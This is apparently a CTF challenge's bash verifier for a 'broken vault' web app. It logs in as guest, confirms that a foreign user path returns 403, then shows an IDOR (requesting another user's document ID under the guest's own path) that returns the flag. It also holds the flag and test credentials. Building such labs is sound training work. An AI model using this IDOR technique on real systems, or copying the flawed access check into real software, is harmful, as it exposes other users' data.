#!/usr/bin/env bash
set -e
cd "$(dirname "$0")"
PORT=8012
FLAG="OWL{v4ult_p4th_c0nfus10n_1d0r_pwn3d_12b8e4}"
BASE="http://127.0.0.1:$PORT"
JAR=$(mktemp)
echo "=== challenge-12-broken-vault ==="
docker compose up -d --build
for i in $(seq 1 40); do curl -sf $BASE/ >/dev/null && break || sleep 1; done
echo "[+] up"
if curl -sf $BASE/ | grep -q "$FLAG"; then echo "FAIL leaked unauthenticated"; exit 1; fi
# login guest
curl -s -c "$JAR" -d "username=guest&password=guest123" $BASE/login -o /dev/null
curl -s -b "$JAR" $BASE/ | grep -q "Hello, guest" || { echo "FAIL login guest"; exit 1; }
echo "[+] login OK"
# own doc
curl -s -b "$JAR" $BASE/users/1/documents/101 | grep -q "shopping list" || { echo "FAIL own doc"; exit 1; }
# cross-user path must be forbidden
if curl -s -b "$JAR" $BASE/users/3/documents/103 | grep -q "$FLAG"; then echo "FAIL cross-path leaks flag directly"; exit 1; fi
curl -s -b "$JAR" $BASE/users/3/documents/103 | grep -qi "forbidden" || { echo "FAIL expected 403 on foreign path"; exit 1; }
echo "[+] foreign path forbidden"
# IDOR via own path + foreign doc id
curl -s -b "$JAR" $BASE/users/1/documents/102 | grep -q "project notes" || { echo "FAIL IDOR alice doc"; exit 1; }
curl -s -b "$JAR" $BASE/users/1/documents/103 | grep -q "$FLAG" || { echo "FAIL flag via IDOR"; exit 1; }
echo "[PASS] IDOR path-confusion → flag"
rm -f "$JAR"
docker compose down
